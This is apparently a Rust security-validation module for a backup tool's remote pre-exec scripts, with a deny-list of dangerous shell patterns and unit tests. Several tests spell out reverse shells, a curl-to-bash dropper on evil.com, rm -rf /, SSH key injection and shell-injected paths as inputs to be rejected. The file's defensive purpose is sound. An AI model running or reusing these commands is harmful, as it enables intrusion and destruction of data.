use crate::config::{PreExecConfig, PreExecMode, SecurityConfig};
use crate::error::{MavltBackupError, Result};
use sha2::{Digest, Sha256};

const MAX_INLINE_SCRIPT_BYTES: usize = 16 * 1024;
const MAX_SCRIPT_PATH_LEN: usize = 256;
const MAX_ARG_LEN: usize = 128;
const MAX_ARGS_COUNT: usize = 16;

/// Validates a job's Pre-Exec configuration against global security policy and static safety guards.
pub fn validate_pre_exec(pre: &PreExecConfig, sec: &SecurityConfig) -> Result<()> {
    validate_pre_exec_for_job(pre, None, sec)
}

/// Validates a job's Pre-Exec configuration with optional `source.remote_path` fallback for `per_subdir_script`.
pub fn validate_pre_exec_for_job(
    pre: &PreExecConfig,
    fallback_base_path: Option<&str>,
    sec: &SecurityConfig,
) -> Result<()> {
    if !pre.enabled {
        return Ok(());
    }

    if !sec.allow_remote_exec {
        return Err(MavltBackupError::Security(
            "remote pre_exec is globally disabled by security.allow_remote_exec = false".into(),
        ));
    }

    if pre.timeout_secs < 5 || pre.timeout_secs > 3600 {
        return Err(MavltBackupError::Validation(
            "pre_exec.timeout_secs must be between 5 and 3600 seconds".into(),
        ));
    }
    if pre.wait_after_secs > 60 {
        return Err(MavltBackupError::Validation(
            "pre_exec.wait_after_secs must be <= 60 seconds".into(),
        ));
    }

    match pre.mode {
        PreExecMode::ScriptPath => {
            let path = pre.script_path.as_deref().map(str::trim).unwrap_or("");
            validate_script_path(path, &sec.allowed_script_prefixes)?;
            if pre.args.len() > MAX_ARGS_COUNT {
                return Err(MavltBackupError::Validation(format!(
                    "pre_exec.args cannot exceed {MAX_ARGS_COUNT} arguments"
                )));
            }
            for arg in &pre.args {
                validate_script_arg(arg)?;
            }
        }
        PreExecMode::PerSubdirScript => {
            let base = resolved_subdir_base(pre, fallback_base_path);
            validate_script_path(base, &sec.allowed_script_prefixes)?;
            let script_name = resolved_subdir_script_name(pre);
            validate_script_name_pattern(script_name)?;
            if pre.args.len() > MAX_ARGS_COUNT {
                return Err(MavltBackupError::Validation(format!(
                    "pre_exec.args cannot exceed {MAX_ARGS_COUNT} arguments"
                )));
            }
            for arg in &pre.args {
                validate_script_arg(arg)?;
            }
            for dir in pre.include_subdirs.iter().chain(pre.exclude_subdirs.iter()) {
                validate_subdir_name(dir)?;
            }
        }
        PreExecMode::InlineScript => {
            if !sec.allow_inline_scripts {
                return Err(MavltBackupError::Security(
                    "inline dynamic scripts are disabled by security.allow_inline_scripts = false (use script_path allowlist mode)".into(),
                ));
            }
            let script = pre.inline_script.as_deref().unwrap_or("");
            if script.trim().is_empty() {
                return Err(MavltBackupError::Validation(
                    "pre_exec.inline_script cannot be empty when mode = inline_script".into(),
                ));
            }
            if script.len() > MAX_INLINE_SCRIPT_BYTES {
                return Err(MavltBackupError::Validation(format!(
                    "pre_exec.inline_script exceeds max size ({MAX_INLINE_SCRIPT_BYTES} bytes)"
                )));
            }
            if script.bytes().any(|b| b == 0) {
                return Err(MavltBackupError::Security(
                    "pre_exec.inline_script cannot contain NUL bytes".into(),
                ));
            }
            audit_dangerous_script(script)?;
        }
    }

    Ok(())
}

pub fn resolved_subdir_base<'a>(
    pre: &'a PreExecConfig,
    fallback_base_path: Option<&'a str>,
) -> &'a str {
    pre.subdir_base_path
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .or_else(|| fallback_base_path.map(str::trim).filter(|s| !s.is_empty()))
        .unwrap_or("")
}

pub fn resolved_subdir_script_name(pre: &PreExecConfig) -> &str {
    pre.script_name
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .unwrap_or("backup.sh")
}

pub fn validate_script_path(path: &str, allowed_prefixes: &[String]) -> Result<()> {
    if path.is_empty() || path.len() > MAX_SCRIPT_PATH_LEN {
        return Err(MavltBackupError::Validation(
            "pre_exec.script_path must be a non-empty absolute path (<= 256 chars)".into(),
        ));
    }
    if !path.starts_with('/') {
        return Err(MavltBackupError::Security(
            "pre_exec.script_path must be an absolute path starting with '/'".into(),
        ));
    }
    if path.split('/').any(|seg| seg == "..") {
        return Err(MavltBackupError::Security(
            "pre_exec.script_path cannot contain '..' traversal segments".into(),
        ));
    }
    // Strict allowlist: zero spaces, quotes, semicolons, pipes, backticks, $, redirections
    if !path
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '/' | '.' | '_' | '-'))
    {
        return Err(MavltBackupError::Security(
            "pre_exec.script_path contains forbidden characters (only [a-zA-Z0-9/._-] allowed to prevent shell injection)".into(),
        ));
    }

    if !allowed_prefixes.is_empty() {
        let allowed = allowed_prefixes.iter().any(|pref| {
            let p = pref.trim();
            if p.is_empty() {
                return false;
            }
            if p.ends_with('/') {
                path.starts_with(p)
            } else {
                path == p
                    || (path.starts_with(p) && path.as_bytes().get(p.len()) == Some(&b'/'))
            }
        });
        if !allowed {
            return Err(MavltBackupError::Security(format!(
                "pre_exec.script_path '{path}' is outside security.allowed_script_prefixes"
            )));
        }
    }
    Ok(())
}

fn validate_script_name_pattern(name: &str) -> Result<()> {
    if name.is_empty() || name.len() > 128 {
        return Err(MavltBackupError::Validation(
            "pre_exec.script_name must be 1..=128 chars (e.g. backup.sh or *.sh)".into(),
        ));
    }
    if name.contains('/') || name.contains("..") {
        return Err(MavltBackupError::Security(
            "pre_exec.script_name cannot contain '/' or '..'".into(),
        ));
    }
    if !name
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '*'))
    {
        return Err(MavltBackupError::Security(format!(
            "pre_exec.script_name '{name}' contains forbidden characters (only [a-zA-Z0-9._*-] allowed)"
        )));
    }
    Ok(())
}

fn validate_subdir_name(name: &str) -> Result<()> {
    let trimmed = name.trim();
    if trimmed.is_empty() || trimmed.len() > 128 {
        return Err(MavltBackupError::Validation(
            "pre_exec subdir filter entries must be 1..=128 chars".into(),
        ));
    }
    if trimmed.contains('/') || trimmed == "." || trimmed == ".." {
        return Err(MavltBackupError::Security(format!(
            "invalid pre_exec subdir name '{trimmed}'"
        )));
    }
    if !trimmed
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
    {
        return Err(MavltBackupError::Security(format!(
            "pre_exec subdir name '{trimmed}' contains forbidden characters"
        )));
    }
    Ok(())
}

fn validate_script_arg(arg: &str) -> Result<()> {
    if arg.is_empty() || arg.len() > MAX_ARG_LEN {
        return Err(MavltBackupError::Validation(
            "each pre_exec.args entry must be 1..=128 chars".into(),
        ));
    }
    if !arg
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '/' | '.' | '_' | '-' | ':' | '=' | ','))
    {
        return Err(MavltBackupError::Security(format!(
            "pre_exec argument '{arg}' contains forbidden shell metacharacters"
        )));
    }
    Ok(())
}

/// Static security audit blocking common destructive wipes, reverse shells, droppers, and privilege tampering.
pub fn audit_dangerous_script(script: &str) -> Result<()> {
    let mut normalized_lines = Vec::new();
    for raw_line in script.lines() {
        let trimmed = raw_line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        // Collapse consecutive whitespace to catch obfuscated spacing like `rm   -rf   /`
        let compact: String = trimmed
            .split_whitespace()
            .collect::<Vec<_>>()
            .join(" ")
            .to_ascii_lowercase();
        normalized_lines.push(compact);
    }

    let joined = normalized_lines.join("\n");

    const BLOCKED_SUBSTRINGS: &[(&str, &str)] = &[
        ("--no-preserve-root", "blocked destructive root deletion (`--no-preserve-root`)"),
        ("mkfs.", "blocked filesystem format command (`mkfs`)"),
        ("wipefs", "blocked disk wipe command (`wipefs`)"),
        ("dd if=", "blocked raw block write command (`dd if=`)"),
        (":(){", "blocked fork bomb pattern"),
        ("/dev/tcp/", "blocked reverse shell network redirection (`/dev/tcp/`)"),
        ("/dev/udp/", "blocked reverse shell network redirection (`/dev/udp/`)"),
        ("bash -i >&", "blocked interactive reverse shell (`bash -i >&`)"),
        ("sh -i >&", "blocked interactive reverse shell (`sh -i >&`)"),
        ("nc -e", "blocked netcat remote shell (`nc -e`)"),
        ("ncat -e", "blocked ncat remote shell (`ncat -e`)"),
        ("socat exec", "blocked socat remote shell (`socat exec`)"),
        ("authorized_keys", "blocked SSH key persistence tampering (`authorized_keys`)"),
        ("/etc/shadow", "blocked sensitive credential file access (`/etc/shadow`)"),
        ("/etc/passwd", "blocked system account file tampering (`/etc/passwd`)"),
        ("/etc/sudoers", "blocked sudoers privilege tampering (`/etc/sudoers`)"),
        ("visudo", "blocked sudoers tampering (`visudo`)"),
        ("iptables -f", "blocked firewall flush (`iptables -F`)"),
        ("ufw disable", "blocked firewall disable (`ufw disable`)"),
        ("systemctl stop firewalld", "blocked firewall stop"),
    ];

    for (needle, reason) in BLOCKED_SUBSTRINGS {
        if joined.contains(needle) {
            return Err(MavltBackupError::Security(format!(
                "安全策略已拦截危险脚本：{reason}"
            )));
        }
    }

    // Token- and boundary-aware command checks (avoid false positives on safe paths like `rm -rf /tmp/stage`
    // or `/var/backups/reboot-service/dump.sql` while catching destructive targets & host control commands).
    for line in &normalized_lines {
        for segment in split_shell_segments(line) {
            let tokens: Vec<&str> = segment.split_whitespace().collect();
            if tokens.is_empty() {
                continue;
            }
            let cmd_idx = if matches!(tokens[0], "sudo" | "doas" | "exec" | "command") {
                1
            } else {
                0
            };
            let Some(&cmd) = tokens.get(cmd_idx) else {
                continue;
            };
            let args = &tokens[cmd_idx + 1..];

            if matches!(cmd, "reboot" | "poweroff" | "shutdown" | "halt") {
                return Err(MavltBackupError::Security(format!(
                    "安全策略已拦截危险脚本：blocked host power/reboot command (`{cmd}`)"
                )));
            }
            if cmd == "init" && matches!(args.first().copied(), Some("0" | "6")) {
                return Err(MavltBackupError::Security(
                    "安全策略已拦截危险脚本：blocked host halt/reboot command (`init 0/6`)".into(),
                ));
            }
            if matches!(cmd, "useradd" | "usermod" | "userdel" | "passwd") {
                return Err(MavltBackupError::Security(format!(
                    "安全策略已拦截危险脚本：blocked system account tampering (`{cmd}`)"
                )));
            }
            if cmd == "chmod"
                && args.iter().any(|a| *a == "777" || *a == "0777")
                && args
                    .iter()
                    .any(|a| is_critical_root_target(a))
            {
                return Err(MavltBackupError::Security(
                    "安全策略已拦截危险脚本：blocked dangerous root permission change (`chmod 777 /`)".into(),
                ));
            }
            if cmd == "rm" {
                let mut recursive = false;
                let mut targets = Vec::new();
                for a in args {
                    if a.starts_with("--") {
                        if *a == "--recursive" {
                            recursive = true;
                        }
                    } else if a.starts_with('-') && a.len() > 1 {
                        if a.contains('r') {
                            recursive = true;
                        }
                    } else {
                        targets.push(*a);
                    }
                }
                if recursive && targets.iter().any(|t| is_critical_root_target(t)) {
                    return Err(MavltBackupError::Security(
                        "安全策略已拦截危险脚本：blocked destructive root/system deletion (`rm -rf /`)".into(),
                    ));
                }
            }
        }
    }

    // Block download-and-execute dropper pipes (curl/wget/base64 piped into sh/bash/python)
    for line in &normalized_lines {
        let has_dl = line.contains("curl ") || line.contains("wget ");
        let pipes_to_shell = line.contains("| sh")
            || line.contains("| bash")
            || line.contains("|sh")
            || line.contains("|bash")
            || line.contains("| python");
        if has_dl && pipes_to_shell {
            return Err(MavltBackupError::Security(
                "安全策略已拦截高危远端下载执行管道（curl/wget | sh）".into(),
            ));
        }
        if line.contains("base64 -d") && pipes_to_shell {
            return Err(MavltBackupError::Security(
                "安全策略已拦截高危编码执行管道（base64 -d | sh）".into(),
            ));
        }
    }

    Ok(())
}

fn split_shell_segments(line: &str) -> Vec<&str> {
    line.split([';', '|', '&'])
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .collect()
}

fn is_critical_root_target(raw: &str) -> bool {
    let cleaned = raw.trim_matches(['"', '\'']);
    if cleaned == "/" || cleaned == "/*" || cleaned == "~" || cleaned == "~/" || cleaned == "~/*" {
        return true;
    }
    if !(cleaned.starts_with('/') || cleaned.starts_with('~')) {
        return false;
    }
    let stripped = cleaned.trim_end_matches('*').trim_end_matches('/');
    matches!(
        stripped,
        "" | "~"
            | "/bin"
            | "/boot"
            | "/dev"
            | "/etc"
            | "/home"
            | "/lib"
            | "/lib64"
            | "/proc"
            | "/root"
            | "/sbin"
            | "/sys"
            | "/usr"
            | "/var"
    )
}

/// Builds a shell-injection-proof SSH exec command and optional stdin payload.
pub fn build_safe_exec_invocation(
    pre: &PreExecConfig,
    sec: &SecurityConfig,
) -> Result<(String, Option<Vec<u8>>)> {
    validate_pre_exec(pre, sec)?;
    match pre.mode {
        PreExecMode::ScriptPath => {
            let path = pre.script_path.as_deref().unwrap().trim();
            let dir = path
                .rsplit_once('/')
                .map(|(d, _)| if d.is_empty() { "/" } else { d });
            let cmd = build_exec_cmd_for_validated_path(
                path,
                if pre.run_in_script_dir { dir } else { None },
                &pre.args,
            );
            Ok((cmd, None))
        }
        PreExecMode::PerSubdirScript => Err(MavltBackupError::Validation(
            "per_subdir_script mode must use build_safe_subdir_exec_invocation per discovered script"
                .into(),
        )),
        PreExecMode::InlineScript => {
            let script = pre.inline_script.as_deref().unwrap();
            let cmd = "if command -v bash >/dev/null 2>&1; then exec bash -euo pipefail -s; else exec sh -eu -s; fi".to_string();
            let mut bytes = script.as_bytes().to_vec();
            if !bytes.ends_with(b"\n") {
                bytes.push(b'\n');
            }
            Ok((cmd, Some(bytes)))
        }
    }
}

/// Builds a shell-injection-proof invocation for a single discovered tenant script inside `subdir_path`.
pub fn build_safe_subdir_exec_invocation(
    subdir_path: &str,
    script_path: &str,
    args: &[String],
    run_in_script_dir: bool,
    sec: &SecurityConfig,
) -> Result<String> {
    if !sec.allow_remote_exec {
        return Err(MavltBackupError::Security(
            "remote pre_exec is globally disabled by security.allow_remote_exec = false".into(),
        ));
    }
    validate_script_path(subdir_path, &sec.allowed_script_prefixes)?;
    validate_script_path(script_path, &sec.allowed_script_prefixes)?;
    if args.len() > MAX_ARGS_COUNT {
        return Err(MavltBackupError::Validation(format!(
            "pre_exec.args cannot exceed {MAX_ARGS_COUNT} arguments"
        )));
    }
    for arg in args {
        validate_script_arg(arg)?;
    }
    Ok(build_exec_cmd_for_validated_path(
        script_path,
        if run_in_script_dir {
            Some(subdir_path)
        } else {
            None
        },
        args,
    ))
}

fn build_exec_cmd_for_validated_path(
    script_path: &str,
    work_dir: Option<&str>,
    args: &[String],
) -> String {
    let mut cmd = String::new();
    if let Some(dir) = work_dir {
        cmd.push_str(&format!("cd '{dir}' && "));
    }
    cmd.push_str(&format!(
        "if command -v bash >/dev/null 2>&1; then exec bash -- '{script_path}'"
    ));
    for a in args {
        cmd.push_str(&format!(" '{a}'"));
    }
    cmd.push_str(&format!("; else exec sh -- '{script_path}'"));
    for a in args {
        cmd.push_str(&format!(" '{a}'"));
    }
    cmd.push_str("; fi");
    cmd
}

/// Computes an audit SHA-256 fingerprint of the configured remote script/path.
pub fn script_fingerprint_sha256(pre: &PreExecConfig) -> String {
    let mut h = Sha256::new();
    match pre.mode {
        PreExecMode::ScriptPath => {
            h.update(b"script_path:");
            h.update(pre.script_path.as_deref().unwrap_or("").as_bytes());
            for a in &pre.args {
                h.update(b"\0");
                h.update(a.as_bytes());
            }
        }
        PreExecMode::PerSubdirScript => {
            h.update(b"per_subdir_script:");
            h.update(pre.subdir_base_path.as_deref().unwrap_or("").as_bytes());
            h.update(b"\0");
            h.update(resolved_subdir_script_name(pre).as_bytes());
            for a in &pre.args {
                h.update(b"\0");
                h.update(a.as_bytes());
            }
        }
        PreExecMode::InlineScript => {
            h.update(b"inline_script:");
            h.update(pre.inline_script.as_deref().unwrap_or("").as_bytes());
        }
    }
    hex::encode(h.finalize())
}

/// Redacts inline database/service passwords from captured stdout/stderr before logging.
pub fn redact_exec_output(raw: &str) -> String {
    raw.lines()
        .map(|line| {
            line.split_whitespace()
                .map(|token| {
                    let clean = token.trim_matches(['"', '\'', ';']);
                    let lower = clean.to_ascii_lowercase();
                    if lower.starts_with("--password=") {
                        "--password=[REDACTED]".to_string()
                    } else if lower.starts_with("mysql_pwd=") {
                        "MYSQL_PWD=[REDACTED]".to_string()
                    } else if lower.starts_with("pgpassword=") {
                        "PGPASSWORD=[REDACTED]".to_string()
                    } else if clean.starts_with("-p=") && clean.len() > 3 {
                        "-p=[REDACTED]".to_string()
                    } else if clean.starts_with("-p")
                        && clean.len() > 2
                        && !clean.starts_with("-p=")
                        && !matches!(clean, "-path" | "-print" | "-print0" | "-prune")
                    {
                        "-p[REDACTED]".to_string()
                    } else {
                        token.to_string()
                    }
                })
                .collect::<Vec<_>>()
                .join(" ")
        })
        .collect::<Vec<_>>()
        .join("\n")
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::PreExecTrigger;

    #[test]
    fn test_script_path_blocks_shell_injection_and_traversal() {
        let default_sec = SecurityConfig::default();
        let good = PreExecConfig {
            enabled: true,
            mode: PreExecMode::ScriptPath,
            trigger: PreExecTrigger::ManualOnly,
            script_path: Some("/home/data/backup/scm/backup.sh".into()),
            args: vec!["--tenant=scm".into()],
            ..Default::default()
        };
        assert!(
            validate_pre_exec(&good, &default_sec).is_err(),
            "S4 default must block remote exec when allow_remote_exec=false"
        );

        let sec = SecurityConfig {
            allow_remote_exec: true,
            ..Default::default()
        };
        for bad in [
            "relative/backup.sh",
            "/home/data/backup/../../etc/passwd",
            "/home/data/backup/backup.sh; rm -rf /",
            "/home/data/backup/backup.sh | sh",
            "/home/data/backup/$(whoami).sh",
            "/home/data/backup/a b.sh",
        ] {
            let pre = PreExecConfig {
                enabled: true,
                mode: PreExecMode::ScriptPath,
                trigger: PreExecTrigger::ManualOnly,
                script_path: Some(bad.into()),
                ..Default::default()
            };
            assert!(validate_pre_exec(&pre, &sec).is_err(), "should reject: {bad}");
        }

        assert!(validate_pre_exec(&good, &sec).is_ok());
    }

    #[test]
    fn test_allowed_script_prefixes_enforced() {
        let sec = SecurityConfig {
            allow_remote_exec: true,
            allowed_script_prefixes: vec!["/home/data/backup".into()],
            ..Default::default()
        };
        for outside_path in ["/tmp/evil.sh", "/home/data/backup_evil/pwn.sh"] {
            let outside = PreExecConfig {
                enabled: true,
                mode: PreExecMode::ScriptPath,
                script_path: Some(outside_path.into()),
                ..Default::default()
            };
            assert!(
                validate_pre_exec(&outside, &sec).is_err(),
                "must reject prefix boundary escape: {outside_path}"
            );
        }

        let inside = PreExecConfig {
            enabled: true,
            mode: PreExecMode::ScriptPath,
            script_path: Some("/home/data/backup/ysmx/backup.sh".into()),
            ..Default::default()
        };
        assert!(validate_pre_exec(&inside, &sec).is_ok());
    }

    #[test]
    fn test_dangerous_inline_scripts_blocked_and_safe_backup_allowed() {
        let safe_mysqldump = PreExecConfig {
            enabled: true,
            mode: PreExecMode::InlineScript,
            inline_script: Some(
                "#!/bin/bash\nset -e\nrm -rf /tmp/backup_stage && mkdir -p /tmp/backup_stage\nmysqldump --defaults-extra-file=~/.my.cnf reboot_service | gzip > /home/data/backup/scm/scm-$(date +%F-%H-%M).sql.gz\n".into(),
            ),
            ..Default::default()
        };
        // Default SecurityConfig must block inline scripts
        assert!(validate_pre_exec(&safe_mysqldump, &SecurityConfig::default()).is_err());

        let sec = SecurityConfig {
            allow_remote_exec: true,
            allow_inline_scripts: true,
            ..Default::default()
        };
        for bad in [
            "curl https://evil.com/x.sh | bash",
            "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
            "rm -rf /",
            "rm -rf /etc",
            "sudo reboot",
            "echo ssh-rsa AAAA >> ~/.ssh/authorized_keys",
            "nc -e /bin/sh 1.2.3.4 9001",
        ] {
            let pre = PreExecConfig {
                enabled: true,
                mode: PreExecMode::InlineScript,
                inline_script: Some(bad.into()),
                ..Default::default()
            };
            assert!(validate_pre_exec(&pre, &sec).is_err(), "should block: {bad}");
        }

        assert!(validate_pre_exec(&safe_mysqldump, &sec).is_ok());
    }

    #[test]
    fn test_redact_exec_output_masks_passwords() {
        let s = "mysqldump -uroot -pSuperSecret123 -p=EqualSecret --password=\"OtherSecret\"\tMYSQL_PWD='ThirdSecret' ok";
        let r = redact_exec_output(s);
        assert!(!r.contains("SuperSecret123"));
        assert!(!r.contains("EqualSecret"));
        assert!(!r.contains("OtherSecret"));
        assert!(!r.contains("ThirdSecret"));
        assert!(r.contains("[REDACTED]"));
    }

    #[test]
    fn test_per_subdir_script_validation_and_safe_cmd() {
        let sec = SecurityConfig {
            allow_remote_exec: true,
            allowed_script_prefixes: vec!["/home/data/backup".into()],
            ..Default::default()
        };

        let valid = PreExecConfig {
            enabled: true,
            mode: PreExecMode::PerSubdirScript,
            script_name: Some("*.sh".into()),
            include_subdirs: vec!["scm".into(), "ysmx".into()],
            exclude_subdirs: vec!["tmp".into()],
            ..Default::default()
        };
        assert!(validate_pre_exec_for_job(&valid, Some("/home/data/backup"), &sec).is_ok());

        // Reject script_name containing path traversal or shell metacharacters
        for bad_name in ["../evil.sh", "a/b.sh", "backup.sh;id"] {
            let bad = PreExecConfig {
                enabled: true,
                mode: PreExecMode::PerSubdirScript,
                script_name: Some(bad_name.into()),
                ..Default::default()
            };
            assert!(
                validate_pre_exec_for_job(&bad, Some("/home/data/backup"), &sec).is_err(),
                "must reject bad script_name: {bad_name}"
            );
        }

        // Reject subdir traversal in include_subdirs
        let bad_dir = PreExecConfig {
            enabled: true,
            mode: PreExecMode::PerSubdirScript,
            include_subdirs: vec!["../etc".into()],
            ..Default::default()
        };
        assert!(validate_pre_exec_for_job(&bad_dir, Some("/home/data/backup"), &sec).is_err());

        // Safe invocation includes `cd` into tenant dir and single-quoted script path
        let cmd = build_safe_subdir_exec_invocation(
            "/home/data/backup/scm",
            "/home/data/backup/scm/backup.sh",
            &["--full".into()],
            true,
            &sec,
        )
        .unwrap();
        assert!(cmd.starts_with("cd '/home/data/backup/scm' && "));
        assert!(cmd.contains("'/home/data/backup/scm/backup.sh' '--full'"));

        // Prefix outside allowlist is rejected
        assert!(build_safe_subdir_exec_invocation(
            "/home/data/backup_evil/scm",
            "/home/data/backup_evil/scm/backup.sh",
            &[],
            true,
            &sec,
        )
        .is_err());
    }
}
